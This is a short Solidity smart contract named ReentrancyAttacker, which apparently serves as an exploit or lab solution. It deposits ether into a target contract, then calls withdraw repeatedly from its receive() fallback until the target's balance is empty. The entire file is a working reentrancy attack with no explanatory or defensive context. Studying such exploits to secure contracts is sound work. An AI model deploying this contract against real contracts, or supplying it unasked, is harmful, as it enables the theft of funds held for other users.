// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVulnerable {
    function deposit() external payable;
    function withdraw() external;
}


contract ReentrancyAttacker {
    IVulnerable public target;

    constructor(address _target) {
        target = IVulnerable(_target);
    }

   function attack() external payable {
    target.deposit{value: msg.value}();
    target.withdraw();
}


   receive() external payable {
    if (address(target).balance > 0) {
        target.withdraw();
    }
}

}
